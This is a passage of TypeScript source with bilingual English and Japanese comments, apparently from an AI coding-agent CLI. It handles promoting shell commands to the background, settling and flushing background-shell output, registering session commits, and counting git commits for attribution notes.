      // non-zero exitCode → fail; everything-null → fail with a generic
      // message.
      // 判定表: `error` → 失敗（起動側の失敗）。0 以外のシグナルはプロセスが kill されたことを意味し（node-pty の
      // `exitCode: 0, signal: N` という形も含む）失敗。次に `exitCode === 0` → 完了、0 以外の exitCode → 失敗、
      // すべて null → 汎用メッセージで失敗。
      if (info.error) return { status: 'failed', failMsg: info.error.message };
      if (isSignalTermination(info.signal)) {
        return {
          status: 'failed',
          failMsg: `Terminated by signal ${info.signal}`,
        };
      }
      if (info.exitCode === 0) return { status: 'completed', failMsg: null };
      if (info.exitCode !== null)
        return {
          status: 'failed',
          failMsg: `Exited with code ${info.exitCode}`,
        };
      // PR-2.5 wave-3: this branch is meant to
      // be unreachable — the service always populates one of
      // `error` / `exitCode` / `signal`. Hitting it means the
      // service emitted a defective settle info object, which is a
      // logic bug. Capture the actual field values in the failure
      // message AND warn-log so the oncall engineer reading
      // `/tasks` or the debug log can tell THIS path apart from the
      // other "failed" branches. (`info.error` has been narrowed to
      // `never` by the preceding `if (info.error) return`, so we
      // can't read `.message` here — by construction it would be
      // `undefined` at runtime anyway.)
      //
      // 日本語
      // PR-2.5 wave-3: この分岐は到達しない想定 — サービスは必ず `error` / `exitCode` / `signal` のいずれかを設定する。
      // ここに来たらサービスが欠陥のある settle 情報オブジェクトを出したということで、ロジックのバグである。
      // 失敗メッセージに実際のフィールド値を含め、さらに警告ログも出して、`/tasks` やデバッグログを読むオンコール担当者が
      // この経路を他の「failed」分岐と区別できるようにする。（`info.error` は直前の `if (info.error) return` で `never` 型に
      // 絞り込まれているので、ここで `.message` は読めない — 構造上、実行時にも `undefined` になる。）
      // 【補足】TypeScript の制御フロー解析による型の絞り込み（narrowing）の例。
      debugLogger.warn(
        `promote: classifySettle all-null fallback hit for ${shellId} — ` +
          `exitCode=${info.exitCode}, signal=${info.signal}, error=undefined`,
      );
      return {
        status: 'failed',
        failMsg: `Exited with unknown status (exitCode=${info.exitCode}, signal=${info.signal}, error=undefined)`,
      };
    };
    const transitionRegistry = (info: ShellPostPromoteSettleInfo) => {
      // `task_stop` aborts the entry before the child necessarily reports
      // its signal. Preserve the user-intended `cancelled` state instead of
      // allowing the later signal settle to overwrite it as `failed`.
      // `task_stop` は、子プロセスがシグナルを報告するより前にエントリを中断することがある。後から来るシグナルによる
      // settle で `failed` に上書きさせず、ユーザーが意図した `cancelled` 状態を保つ。
      if (entryAc.signal.aborted) {
        registry.cancel(shellId, info.endTime);
        return;
      }
      const cls = classifySettle(info);
      if (cls.status === 'completed') {
        registry.complete(shellId, info.exitCode as number, info.endTime);
      } else {
        registry.fail(shellId, cls.failMsg as string, info.endTime);
      }
    };
    // Session-commit registration for the promoted path (#12514 A.3).
    // `execute()` returns the promote ToolResult without reaching the
    // foreground registration block, so a commit landed by a promoted
    // command would never earn the amend exemption. The pre-spawn HEAD
    // state arrives from the caller, gated there on
    // `attributableInCwd` (and non-sandboxed), so a null here means the
    // command carried no commit recognisable as landing in our cwd —
    // `cd /elsewhere && git commit` stays unregistered exactly as the
    // foreground path leaves it. An unborn HEAD is a distinct value:
    // `rev-parse --git-dir` succeeded but `HEAD` had no commit yet, so a
    // root commit from this command is still attributable (#12514-D).
    //
    // Registration is settle-only by design: the commit can land at any
    // point in the backgrounded child's life, and the only moment this
    // path can observe "the child is done" is its settle. So for a child
    // that is still running the exemption arrives later than the
    // ToolResult that precedes it (pinned by the deferred-settle row in
    // `shell.session-commit-tracking.test.ts`), and for a child that
    // never settles (`npm run dev`, `tail -f`) it never arrives. Closing
    // that needs a probe independent of the settle, which is a different
    // mechanism than this PR's; the promote handoff probe alone would
    // still miss a commit that lands after the user pressed Ctrl+B.
    //
    // 日本語
    // 昇格経路でのセッションコミット登録（#12514 A.3）。`execute()` はフォアグラウンドの登録ブロックに到達せずに
    // 昇格の ToolResult を返すので、昇格したコマンドが作ったコミットは amend 免除を得られないままになる。起動前の
    // HEAD 状態は呼び出し側から渡され、そこで `attributableInCwd`（とサンドボックス外）でゲートされているので、ここで
    // null なら、コマンドは cwd に入ると認識できるコミットを含んでいない — `cd /elsewhere && git commit` は
    // フォアグラウンド経路と同じく未登録のまま。unborn の HEAD は別の値: `rev-parse --git-dir` は成功したが `HEAD` に
    // まだコミットが無かったので、このコマンドによるルートコミットは依然として帰属付与可能（#12514-D）。
    //
    // 登録は設計上 settle 時だけ: コミットはバックグラウンド化した子プロセスの生存期間中のどの時点でも作られうるが、
    // この経路が「子プロセスが終わった」と観測できるのは settle の瞬間だけ。よって、まだ実行中の子プロセスでは
    // 免除はそれより前に返る ToolResult より遅れて届き（`shell.session-commit-tracking.test.ts` の deferred-settle の
    // 行で固定）、決して settle しない子プロセス（`npm run dev`、`tail -f`）では決して届かない。これを塞ぐには settle と
    // 独立した確認手段が必要で、それはこの PR とは別の仕組みになる。昇格の引き継ぎ時の確認だけでは、ユーザーが
    // Ctrl+B を押した後に作られたコミットはやはり取りこぼす。
    let promotedCommitRegistration: Promise<void> | null = null;
    // Snapshot the registry generation at promote time. `Config.
    // setApprovalMode` clears the session-commit registry on every real
    // transition because exemptions must not carry across that boundary
    // — but this registration fires when the child exits, arbitrarily
    // later, so without the check a settle landing after such a
    // transition writes the exemption straight back into the cleared
    // registry.
    // 昇格時点のレジストリの世代番号をスナップショットする。`Config.setApprovalMode` は実際のモード遷移のたびに
    // セッションコミットのレジストリを消去する（免除がその境界を越えて持ち越されてはならないため）— だがこの登録は
    // 子プロセスが終了したとき、つまり任意の時間だけ後に発火するので、このチェックが無いと、そうした遷移の後に来た
    // settle が、消去済みのレジストリに免除をそのまま書き戻してしまう。
    const registrationGeneration = getSessionCommitGeneration();
    const registerPromotedCommit = (): void => {
      if (headBeforeCommand === null || promotedCommitRegistration !== null) {
        return;
      }
      if (getSessionCommitGeneration() !== registrationGeneration) {
        // Fail-closed: the registry this decision was made against no
        // longer exists, so the exemption it would grant is stale. The
        // agent's own commit stays amend-blocked until it commits again
        // inside the current registry generation.
        // 安全側に倒す（fail-closed）: この判断の前提だったレジストリはもう存在しないので、付与されるはずの免除は
        // 古い。エージェント自身のコミットは、現在のレジストリ世代の中で再度コミットするまで amend がブロックされたまま。
        debugLogger.warn(
          `promote: skipping session-commit registration in ${cwd}: the ` +
            `session-commit registry was cleared (approval-mode transition or ` +
            `session end) after this command was promoted, so the exemption ` +
            `must not carry across that boundary.`,
        );
        return;
      }
      promotedCommitRegistration = this.trackSessionCommit(
        cwd,
        headBeforeCommand.sha,
        // Lineage, not mere difference. This runs when the backgrounded
        // child exits — arbitrarily later than the caller's pre-spawn
        // capture — so a commit anybody else lands in this repository
        // while the child runs is the newest `commit:` entry by then,
        // and `head.sha !== preHead` alone would adopt it: the foreign
        // commit would earn the amend exemption and the promoted one
        // would lose its own. Requiring that entry to have moved HEAD
        // *from* `preHead` rejects the foreign one unless this command's
        // own commit landed first; a foreign commit landed straight on
        // `preHead` still passes — the #12523 residue disclosed on
        // `trackSessionCommit`'s `requirePredecessor`.
        //
        // 日本語
        // 単なる差分ではなく系譜（lineage）で判定する。これはバックグラウンド化した子プロセスの終了時、つまり
        // 呼び出し側の起動前取得から任意の時間だけ後に実行されるので、子プロセスの実行中に誰かがこのリポジトリに
        // 作ったコミットがその時点で最新の `commit:` エントリになっていることがあり、`head.sha !== preHead` だけだと
        // それを採用してしまう: 外部のコミットが amend 免除を得て、昇格したコマンド自身のコミットは免除を失う。
        // そのエントリが HEAD を `preHead`「から」動かしたことを要求すれば、このコマンド自身のコミットが先に
        // 作られていない限り外部のコミットは弾かれる。`preHead` の直上に作られた外部コミットは依然として通る —
        // これは `trackSessionCommit` の `requirePredecessor` で開示されている #12523 の残課題である。
        headBeforeCommand.unborn ? null : headBeforeCommand.sha,
      ).catch((err: unknown) => {
        // Registration must never break the settle path — a failure
        // here costs the exemption (fail-closed), nothing more.
        // 登録が settle 経路を壊すことがあってはならない — ここでの失敗で失うのは免除だけ（安全側）。
        debugLogger.warn(
          `promote: session-commit registration failed: ${getErrorMessage(err)}`,
        );
      });
    };
    promoteArtifacts.onSettleWired = (info) => {
      // The child has exited — if the promoted command landed a commit
      // in our cwd, this is the moment to register it (the foreground
      // path's equivalent runs after the foreground result resolves).
      // 子プロセスが終了した — 昇格したコマンドが cwd にコミットを作ったなら、今が登録のタイミング
      // （フォアグラウンド経路での同等の処理は、フォアグラウンドの結果が確定した後に実行される）。
      registerPromotedCommit();
      // Synchronous observation — the child has exited; classify now
      // so the model-facing copy can branch correctly even when the
      // registry transition is deferred behind the stream's flush.
      // 同期的な観測 — 子プロセスは終了した。今すぐ分類し、レジストリの遷移がストリームのフラッシュ待ちで
      // 遅れても、モデル向け文面が正しく分岐できるようにする。
      const cls = classifySettle(info);
      postPromoteFinalStatus = cls.status;
      postPromoteSettleObserved = true;
      // Wait for the output stream to fully FLUSH before transitioning
      // the registry. `stream.end()` is asynchronous — pending writes
      // can still be in the libuv queue when it returns. Without the
      // 'finish' wait, `/tasks` consumers can observe the entry as
      // `completed`/`failed` and read the output file BEFORE the
      // trailing bytes are on disk, producing truncated logs.
      // レジストリを遷移させる前に、出力ストリームが完全に「フラッシュ」されるのを待つ。`stream.end()` は非同期で、
      // 戻った時点でも保留中の書き込みが libuv のキューに残っていることがある。'finish' を待たないと、`/tasks` の
      // 利用側がエントリを `completed`/`failed` と観測し、末尾のバイトがディスクに書かれる前に出力ファイルを読んで、
      // ログが途切れる。
      const stream = promoteArtifacts.stream;
      // PR-2.5 wave-3: drain the pre-settle
      // buffer to the stream BEFORE nulling the shared slot. Service-
      // side `onData` callbacks that race the foreground finalizer
      // can land chunks in the buffer between when the wire fires
      // and when the buffer drain (during stream-open) sees them.
      // Without this drain those chunks are stranded. AND latch
      // `streamClosed` together with the null so that any
      // chunk arriving AFTER `.end()` (during the flush window —
      // unlikely once the service has emitted settle, but kernel
      // buffers can deliver late on PTY) is DROPPED via the
      // `else if (promoteArtifacts.streamClosed)` arm in `onData`
      // instead of being pushed into the now-undrainable buffer.
      //
      // 日本語
      // PR-2.5 wave-3: 共有の枠を null にする「前」に、settle 前のバッファをストリームへ流し込む。フォアグラウンドの
      // 仕上げ処理と競合するサービス側の `onData` コールバックは、配線が発火してから（ストリームを開く際の）バッファの
      // 流し込みがそれを見るまでの間に、チャンクをバッファへ積むことがある。この流し込みが無いとそれらのチャンクは
      // 取り残される。さらに null 化と同時に `streamClosed` もラッチし、`.end()` の「後」（フラッシュ区間中 — サービスが
      // settle を出した後ではまれだが、PTY ではカーネルバッファが遅れて届くことがある）に届いたチャンクを、もう流し込め
      // ないバッファに積むのではなく、`onData` の `else if (promoteArtifacts.streamClosed)` 分岐で「捨てる」ようにする。
      if (stream) {
        while (promoteArtifacts.buffer.length > 0) {
          try {
            stream.write(promoteArtifacts.buffer.shift()!);
          } catch (writeErr) {
            // Stream write failure during pre-end drain — log + drop,
            // same recovery posture as the foreground `onData` write
            // path. The error event will fire async if the stream is
            // dead, latching `streamClosed` via the 'error' handler.
            // end 前の流し込み中のストリーム書き込み失敗 — ログを出して捨てる。フォアグラウンドの `onData` の書き込み経路と
            // 同じ回復方針。ストリームが死んでいれば error イベントが非同期に発火し、'error' ハンドラ経由で
            // `streamClosed` がラッチされる。
            debugLogger.warn(
              `promote: pre-end buffer drain write failed: ${getErrorMessage(writeErr)}`,
            );
          }
        }
      }
      promoteArtifacts.stream = null;
      promoteArtifacts.streamClosed = true;
      if (!stream) {
        // No stream (open failed or already ended) — transition right
        // away, no flush to wait on.
        // ストリームが無い（オープン失敗か終了済み）— 待つべきフラッシュも無いので即座に遷移させる。
        transitionRegistry(info);
        return;
      }
      endStreamThenSettle(stream, 'promote', shellId, () =>
        transitionRegistry(info),
      );
    };
    // Drain a settle that landed BEFORE the wire installed (fast
    // commands can exit between `result.promoted` and this line).
    // After this call returns, `postPromoteSettleObserved` is true
    // if a settle was queued — that's the case the model-facing copy
    // below branches on so the message doesn't say "Status: running"
    // for a process that already finished during the registration
    // window.
    // 配線の設置「前」に来た settle を処理する（速いコマンドは `result.promoted` とこの行の間に終了しうる）。
    // この呼び出しの後、settle がキューにあったなら `postPromoteSettleObserved` は true — 下のモデル向け文面は
    // このケースで分岐し、登録の区間中にすでに終了したプロセスについて「Status: running」と言わないようにする。
    if (promoteArtifacts.settleQueued) {
      const queued = promoteArtifacts.settleQueued;
      promoteArtifacts.settleQueued = null;
      promoteArtifacts.onSettleWired(queued);
    }
    promoteReason?.onRegistered?.(shellId);
    // When the settle was already queued (a fast-settling promoted
    // command), the registration probe kicked off above is in flight —
    // await it so the exemption is in place by the time the ToolResult
    // is returned. For a still-running child this is null and costs
    // nothing; the registration then completes via `onSettleWired`
    // whenever the child exits.
    // settle がすでにキューにあった（すぐ確定した昇格コマンド）場合、上で開始した登録の確認処理が進行中なので、
    // ToolResult を返す時点までに免除が整うよう await する。まだ実行中の子プロセスではこれは null で何のコストも無く、
    // 登録は子プロセスが終了したときに `onSettleWired` 経由で完了する。
    await promotedCommitRegistration;

    // Build the model-facing status line based on whether the settle
    // was observed synchronously (i.e. the child has exited). Branch
    // on `postPromoteSettleObserved` rather than the post-flush latch
    // — see the flag block above for the rationale.
    // settle が同期的に観測されたか（つまり子プロセスが終了したか）に基づいて、モデル向けのステータス行を作る。
    // フラッシュ後のラッチではなく `postPromoteSettleObserved` で分岐する — 理由は上のフラグの説明を参照。
    const statusLine = postPromoteSettleObserved
      ? `Status: ${postPromoteFinalStatus ?? 'settled'}. PID: ${result.pid ?? '(unknown)'}.`
      : `Status: running. PID: ${result.pid ?? '(unknown)'}.`;
    const statusFileLine = statusFileGuidance(outputPath);
    const inspectLine = `To inspect: \`/tasks\` (text), the Background tasks dialog (↓ + Enter on the footer pill), or \`Read\` the output file directly.`;
    const stopLine = postPromoteSettleObserved
      ? `Process has already exited; no \`task_stop\` needed (the entry is observable in \`/tasks\` for inspection).`
      : `To stop the now-background process: \`task_stop({ task_id: '${shellId}' })\`.`;
    const llmContent = [
      promoteReason?.forUserMessage === true
        ? `Foreground command "${commandToExecute}" was moved to the background as ${shellId}, without being interrupted, so that a message from the user could reach you.`
        : `Foreground command "${commandToExecute}" promoted to background as ${shellId}.`,
      statusLine,
      `Output snapshot at promote time saved to: ${outputPath}`,
      statusFileLine,
      inspectLine,
      stopLine,
    ].join('\n');

    debugLogger.debug(
      `promote: registered ${shellId} (pid=${result.pid}) — outputPath=${outputPath}`,
    );

    return {
      llmContent,
      returnDisplay: `Promoted to background: ${shellId}`,
      ...(promoteReason?.forUserMessage === true && {
        keptWhenCancelled: true,
      }),
    };
  }

  /**
   * Background-execution path: spawn the command into a managed registry
   * entry instead of detaching with `&`. Output streams to a per-shell file
   * the agent can `Read`; cancellation flows through the entry's
   * AbortController; the registry's terminal status is set when the process
   * exits. Returns immediately so the agent's turn isn't blocked.
   *
   * 日本語
   * バックグラウンド実行の経路: `&` で切り離すのではなく、管理されたレジストリのエントリとしてコマンドを起動する。
   * 出力はシェルごとのファイルにストリームされ、エージェントはそれを `Read` できる。キャンセルはエントリの
   * AbortController を通じて伝わり、プロセス終了時にレジストリの終了状態が設定される。エージェントのターンを
   * ブロックしないよう即座に戻る。
   */
  private async executeBackground(
    signal: AbortSignal,
    shellExecutionConfig?: ShellExecutionConfig,
  ): Promise<ToolResult> {
    const strippedCommand = stripShellWrapper(this.params.command);

    // The background lifecycle (BackgroundShellRegistry) doesn't run
    // the post-command attribution path — there's no clean place to
    // hook pre/post-HEAD comparison and `git notes` writes between
    // the early `Background shell started` return and the eventual
    // process exit. Allowing `git commit` to slip through would leave
    // the new commit without notes and let stale per-file attribution
    // leak into the next foreground commit. Refuse the request and
    // tell the user to run it foreground.
    //
    // Use the broader `hasCommit` flag rather than `attributableInCwd`:
    // `cd /elsewhere && git commit` should still be refused even
    // though we wouldn't attribute it.
    //
    // 日本語
    // バックグラウンドのライフサイクル（BackgroundShellRegistry）はコマンド後の帰属処理を実行しない — 早期の
    // `Background shell started` の返却から最終的なプロセス終了までの間に、HEAD の前後比較と `git notes` の書き込みを
    // 差し込むきれいな場所が無いため。`git commit` を通してしまうと、新しいコミットに note が付かず、古いファイル単位の
    // 帰属情報が次のフォアグラウンドのコミットに漏れ出す。要求を拒否し、フォアグラウンドで実行するようユーザーに伝える。
    //
    // `attributableInCwd` ではなく広い方の `hasCommit` フラグを使う: `cd /elsewhere && git commit` は、帰属付与は
    // しないとしても、やはり拒否すべきである。
    if (
      gitCommitContext(
        strippedCommand,
        this.params.directory || this.config.getTargetDir(),
      ).hasCommit
    ) {
      return {
        llmContent:
          'Refusing to run `git commit` in background mode: AI-attribution notes ' +
          'are written by the foreground completion path. Re-run the commit ' +
          'with is_background=false (or split it out of the compound command).',
        returnDisplay:
          'Refused: `git commit` is not supported in background shell mode.',
      };
    }
    // Strip a single bare trailing `&` (the bash background operator) before
    // spawn: bash treats it as background-detach, exits the wrapper
    // immediately, and the real child outlives the wrapper — the registry
    // would settle as `completed` while the shell is still running, and
    // chunked output would land on a closed stream. The managed path is
    // itself the backgrounding mechanism, so the trailing `&` is redundant.
    //
    // Deliberately precise: do not touch `&&` (logical AND), `\&` (escaped
    // literal `&`), or commands without a trailing `&`. Earlier `\s*&+\s*$`
    // was both too greedy (it ate `&&` and `\&`) and a ReDoS hazard on
    // long all-`&` inputs. Plain string checks here are linear and clearer
    // than a lookbehind regex.
    //
    // Operate on the trimmed *original* command so leading env assignments
    // / shell wrappers survive through to execution; ShellExecutionService
    // re-runs the user-approved invocation verbatim.
    //
    // 日本語
    // 起動前に、末尾の単独の `&`（bash のバックグラウンド演算子）を 1 つ取り除く: bash はそれをバックグラウンドへの
    // 切り離しとして扱い、ラッパーは即座に終了して本当の子プロセスがラッパーより長生きする — シェルがまだ実行中なのに
    // レジストリは `completed` で確定し、分割された出力は閉じたストリームに書かれてしまう。管理された経路自体が
    // バックグラウンド化の仕組みなので、末尾の `&` は冗長である。
    //
    // 意図的に厳密にしている: `&&`（論理 AND）、`\&`（エスケープされたリテラルの `&`）、末尾に `&` の無いコマンドには
    // 触れない。以前の `\s*&+\s*$` は貪欲すぎ（`&&` や `\&` を食べた）、しかも `&` だけの長い入力で ReDoS の危険が
    // あった。ここでの素朴な文字列判定は線形時間で、後読み（lookbehind）正規表現より分かりやすい。
    //
    // trim しただけの「元の」コマンドに対して処理するので、先頭の環境変数代入やシェルラッパーは実行まで保持される。
    // ShellExecutionService はユーザーが承認した呼び出しをそのまま再実行する。
    const trimmedOriginal = this.params.command.trim();
    const noTrailingAmp = stripTrailingBackgroundAmp(trimmedOriginal);
    if (noTrailingAmp !== trimmedOriginal) {
      debugLogger.warn(
        'Stripped trailing & from background shell command — managed path handles backgrounding',
      );
    }
    const processedCommand = this.config.getShellExecutionSandbox?.()
      ? noTrailingAmp
      : this.addAttributionToPR(this.addCoAuthorToGitCommit(noTrailingAmp));
    const cwd = this.params.directory || this.config.getTargetDir();

    // Output goes under the project temp dir (which `ReadFileTool`
    // auto-allows by default), so the LLM can `Read` the captured output
    // without bouncing off a permission prompt — important because
    // background-agent contexts can't surface interactive prompts.
    // 出力はプロジェクトの一時ディレクトリ（`ReadFileTool` が既定で自動許可する）の下に置くので、LLM は権限確認に
    // 阻まれずに取り込んだ出力を `Read` できる — バックグラウンドエージェントの文脈では対話的な確認を出せないため重要。
    const outputDir = path.join(
      this.config.storage.getProjectTempDir(),
      'background-shells',
      this.config.getSessionId(),
    );
    fs.mkdirSync(outputDir, { recursive: true });

    const shellId = `bg_${crypto.randomBytes(4).toString('hex')}`;
    const outputPath = path.join(outputDir, `shell-${shellId}.output`);

    // Background shells are explicitly independent of the current turn:
    // the user pressing Ctrl+C on a turn (which aborts `signal`) should
    // NOT kill a long-running dev server / watcher they intentionally
    // backgrounded. Cancellation flows only through the entry's own
    // AbortController, driven by future `task_stop` integration (#3471).
    // The `signal` parameter is still honored for the synchronous early
    // return below (don't even spawn if the agent already aborted), but
    // we deliberately do not forward it.
    //
    // 日本語
    // バックグラウンドシェルは現在のターンから明示的に独立している: ユーザーがターン中に Ctrl+C を押しても
    // （`signal` が中断される）、意図的にバックグラウンド化した長時間動く開発サーバーやウォッチャーを kill しては
    // ならない。キャンセルはエントリ自身の AbortController だけを通じて伝わり、将来の `task_stop` 連携（#3471）が
    // それを駆動する。`signal` 引数は下の同期的な早期 return（エージェントがすでに中断していたら起動すらしない）には
    // 使われるが、意図的に転送はしない。
    // 【注意: 実装との差異】このメソッド内では `signal` を早期 return の判定にも使っていない（呼び出し元の execute() が
    // 事前に signal.aborted を確認している）。また `task_stop` 連携は「将来」ではなく既に存在する。
    const entryAc = new AbortController();

    const outputStream = fs.createWriteStream(outputPath, { flags: 'w' });
    // Without an 'error' listener, a write failure (disk full, permission
    // change, fs going away) would surface as an uncaught exception and
    // kill the entire CLI session. Log + drop is the sane default — the
    // process keeps running, the registry still settles via resultPromise.
    // 'error' リスナーが無いと、書き込み失敗（ディスク満杯、権限変更、ファイルシステムの消失）が捕捉されない例外として
    // 表面化し、CLI セッション全体を落としてしまう。ログを出して捨てるのが妥当な既定 — プロセスは動き続け、
    // レジストリは resultPromise 経由で引き続き確定する。
    outputStream.on('error', (err) => {
      debugLogger.warn(
        `background shell ${shellId} output write error: ${err.message}`,
      );
    });

    const startTime = Date.now();
    const registration: ShellTaskRegistration = {
      shellId,
      command: processedCommand,
      cwd,
      status: 'running',
      startTime,
      outputPath,
      abortController: entryAc,
    };

    let executionHandle;
    try {
      executionHandle = await executeRuntimeShell(
        this.config,
        processedCommand,
        cwd,
        (event: ShellOutputEvent) => {
          if (event.type === 'data' && typeof event.chunk === 'string') {
            // Strip ANSI escape codes (color, cursor-move, clear-screen) before
            // writing — agents read the file as plain text, and dev servers /
            // build tools spam plenty of escape sequences that would render as
            // garbage. Costs ~one regex per chunk; cheap relative to disk I/O.
            // 書き込む前に ANSI エスケープコード（色、カーソル移動、画面クリア）を除去する — エージェントはファイルを
            // プレーンテキストとして読むが、開発サーバーやビルドツールは大量のエスケープシーケンスを出し、それらは
            // 文字化けとして見える。チャンクごとに正規表現 1 回程度のコストで、ディスク I/O に比べれば安い。
            outputStream.write(stripAnsi(event.chunk));
          }
          // ANSI array chunks and binary streams are not written to the output
          // file: agents read the file as plain text and binary spam would be
          // unhelpful.
          // ANSI の配列チャンクとバイナリストリームは出力ファイルに書かない: エージェントはファイルをプレーンテキスト
          // として読み、バイナリの羅列は役に立たないため。
        },
        entryAc.signal,
        // Background shells are non-interactive by design — no terminal to
        // attach a PTY to, no human to type at it. Force the child_process
        // path so we don't pull in node-pty for fire-and-forget commands.
        // バックグラウンドシェルは設計上非対話的 — PTY を接続する端末も、入力する人間もいない。child_process 経路を
        // 強制し、投げっぱなしのコマンドのために node-pty を読み込まないようにする。
        false,
        shellExecutionConfig ?? {},
        // Stream stdout/stderr through to the output file as chunks arrive.
        // Default child_process mode buffers until exit, which would leave
        // dev-server / watcher output files empty until the process dies.
        // stdout/stderr をチャンクの到着ごとに出力ファイルへ流す。既定の child_process モードは終了までバッファするので、
        // 開発サーバーやウォッチャーの出力ファイルがプロセス終了まで空のままになってしまう。
        { streamStdout: true },
      );
    } catch (error) {
      outputStream.destroy();
      try {
        fs.rmSync(outputPath, { force: true });
      } catch (cleanupError) {
        debugLogger.warn(
          `background shell ${shellId} output cleanup failed: ${getErrorMessage(cleanupError)}`,
        );
      }
      throw error;
    }
    const { result: resultPromise, pid } = executionHandle;

    if (pid !== undefined) registration.pid = pid;
    const registry = this.config.getBackgroundShellRegistry();
    // Symmetric with the promote path above: `register` is internally
    // safe today (Map.set + emit), but a throwing subscriber would
    // propagate here and leave the already-spawned child + open output
    // stream unreachable by `/tasks` / `task_stop`. Best-effort abort
    // the child, tear down the stream, and re-throw so the launch fails
    // visibly instead of leaking.
    // 上の昇格経路と対称: `register` は現状内部的に安全（Map.set + イベント発行）だが、購読者が例外を投げるとここまで
    // 伝播し、起動済みの子プロセスと開いた出力ストリームが `/tasks` / `task_stop` から到達不能になる。ベストエフォートで
    // 子プロセスを中断し、ストリームを片付け、例外を再送出して、リークさせずに起動失敗を目に見える形にする。
    try {
      registry.register(registration);
    } catch (e) {
      debugLogger.warn(
        `background shell ${shellId} register threw (pid=${pid}) — aborting orphan child: ${
          e instanceof Error ? e.message : String(e)
        }`,
      );
      try {
        entryAc.abort();
      } catch {
        /* swallow — we're already in an error path （握りつぶす — すでにエラー経路にいる） */
      }
      try {
        outputStream.destroy();
      } catch {
        /* swallow — we're already in an error path （握りつぶす — すでにエラー経路にいる） */
      }
      throw e;
    }

    // Settle in the background — do NOT await here, the agent should be
    // unblocked immediately.
    //
    // Same flush-ordering hazard as the promote settle path: transition
    // the registry only after the output stream has flushed, so the
    // status sidecar can't report a terminal state while the trailing
    // output bytes are still in the libuv queue. The exit timestamp is
    // captured BEFORE the flush wait — endTime records when the child
    // exited, not when its bytes reached disk.
    //
    // 日本語
    // バックグラウンドで確定させる — ここで await してはならない。エージェントは即座にブロック解除されるべきだから。
    //
    // 昇格の settle 経路と同じフラッシュ順序の危険がある: レジストリの遷移は出力ストリームがフラッシュされた後に
    // だけ行い、末尾の出力バイトがまだ libuv のキューにある間にステータスのサイドカーが終了状態を報告しないようにする。
    // 終了時刻はフラッシュ待ちの「前」に取る — endTime は子プロセスが終了した時刻であって、バイトがディスクに届いた
    // 時刻ではない。
    // 【補足】`void promise.then(...)` は、Promise を意図的に待たないことを明示する書き方（未処理 Promise の lint 対策も兼ねる）。
    void resultPromise.then(
      (result) => {
        const endTime = Date.now();
        endStreamThenSettle(outputStream, 'background', shellId, () => {
          if (entryAc.signal.aborted) {
            if (registry.get(shellId)?.status === 'running') {
              registry.cancel(shellId, endTime);
            }
          } else if (
            result.error ||
            (result.exitCode !== null && result.exitCode !== 0) ||
            isSignalTermination(result.signal)
          ) {
            // Non-zero exit / killed by signal / spawn error all count as failed.
            // Treating them as `completed` would let `/tasks` (and any future
            // model-facing notification) misreport a failed `npm test` or
            // `false` command as a success.
            // 0 以外の終了 / シグナルによる kill / 起動エラーはすべて失敗とみなす。`completed` として扱うと、`/tasks`
            // （や将来のモデル向け通知）が、失敗した `npm test` や `false` コマンドを成功と誤って報告してしまう。
            const reason = result.error
              ? result.error.message
              : isSignalTermination(result.signal)
                ? `terminated by signal ${result.signal}`
                : `exited with code ${result.exitCode}`;
            registry.fail(shellId, reason, endTime);
          } else {
            registry.complete(shellId, result.exitCode ?? 0, endTime);
          }
        });
      },
      (err) => {
        const endTime = Date.now();
        endStreamThenSettle(outputStream, 'background', shellId, () =>
          registry.fail(shellId, getErrorMessage(err), endTime),
        );
      },
    );

    const pidLine = pid !== undefined ? `pid: ${pid}\n` : '';
    return {
      llmContent:
        `Background shell started.\n` +
        `id: ${shellId}\n` +
        pidLine +
        `output file: ${outputPath}\n` +
        `${statusFileGuidance(outputPath)}\n` +
        `To inspect: /tasks (text) or the interactive Background tasks dialog (focus the footer Background tasks pill, then Enter — detail view + live updates). Read the output file directly to view the captured output.`,
      returnDisplay: `Background shell ${shellId} started${pid !== undefined ? ` (pid ${pid})` : ''}.`,
    };
  }

  /**
   * Count the commits between `preHead` (exclusive) and `postHead`
   * (inclusive). SHA-pinned on both ends so a post-commit hook moving
   * HEAD between this check and the note write can't change the
   * answer (`HEAD~1..HEAD` here would race the same TOCTOU window
   * the diff calls were just pinned against). Returns 0 if either
   * side is unreadable. Goes through `child_process.execFile` with
   * argv to stay independent of the mockable `ShellExecutionService`.
   *
   * 日本語
   * `preHead`（含まない）から `postHead`（含む）までのコミット数を数える。両端を SHA で固定しているので、この確認と
   * note の書き込みの間に post-commit フックが HEAD を動かしても答えは変わらない（ここで `HEAD~1..HEAD` を使うと、
   * 差分取得の呼び出しを固定して塞いだのと同じ TOCTOU（確認時と使用時のずれ）の区間で競合してしまう）。
   * どちらかの側が読めなければ 0 を返す。モック可能な `ShellExecutionService` から独立させるため、argv 付きの
   * `child_process.execFile` を使う。
   * 【補足】1 回のコマンドで複数コミットが作られた場合に、帰属情報を最後のコミットへまとめて付けてしまわないための判定に使う。
   */
  private async countCommitsAfter(
    cwd: string,
    preHead: string,
    postHead: string,
  ): Promise<number> {
    return this.runGitCount(cwd, [
      'rev-list',
      '--count',
      `${preHead}..${postHead}`,
    ]);
  }

  /**
   * Count commits reachable from `postHead` when the repo had no prior
   * HEAD before the user's command — i.e. the very first commit (or
   * compound `init && commit && commit ...`). Without this fallback
   * the multi-commit guard would be skipped on a brand-new repo and
   * mis-attribute combined data to the final commit. SHA-pinned for
   * the same reason as `countCommitsAfter`.
   *
   * 日本語
   * ユーザーのコマンド実行前にリポジトリに HEAD が無かった場合（つまり最初のコミット、または複合コマンドの
   * `init && commit && commit ...`）に、`postHead` から到達可能なコミット数を数える。このフォールバックが無いと、
   * 新規リポジトリでは複数コミットのガードがスキップされ、まとめたデータを最後のコミットに誤って帰属させてしまう。
   * `countCommitsAfter` と同じ理由で SHA を固定している。
   */
  private async countCommitsFromRoot(
    cwd: string,
    postHead: string,
  ): Promise<number> {
    return this.runGitCount(cwd, ['rev-list', '--count', postHead]);
  }

  /** Shared helper for the two `rev-list --count` invocations. （2 つの `rev-list --count` 呼び出しで共有するヘルパー。失敗時やタイムアウト 2 秒超過時は 0） */
  private async runGitCount(cwd: string, args: string[]): Promise<number> {
    return new Promise((resolve) => {
      const child = childProcess.execFile(
        'git',
        args,
        { cwd, timeout: 2000, windowsHide: true },
        (error, stdout) => {
          if (error) {
            resolve(0);
            return;
          }
          const n = parseInt(String(stdout).trim(), 10);
          resolve(Number.isFinite(n) && n > 0 ? n : 0);
        },
      );
      child.on('error', () => {});
    });
  }

  /**
   * Read the current HEAD SHA, or null if unavailable (no commits
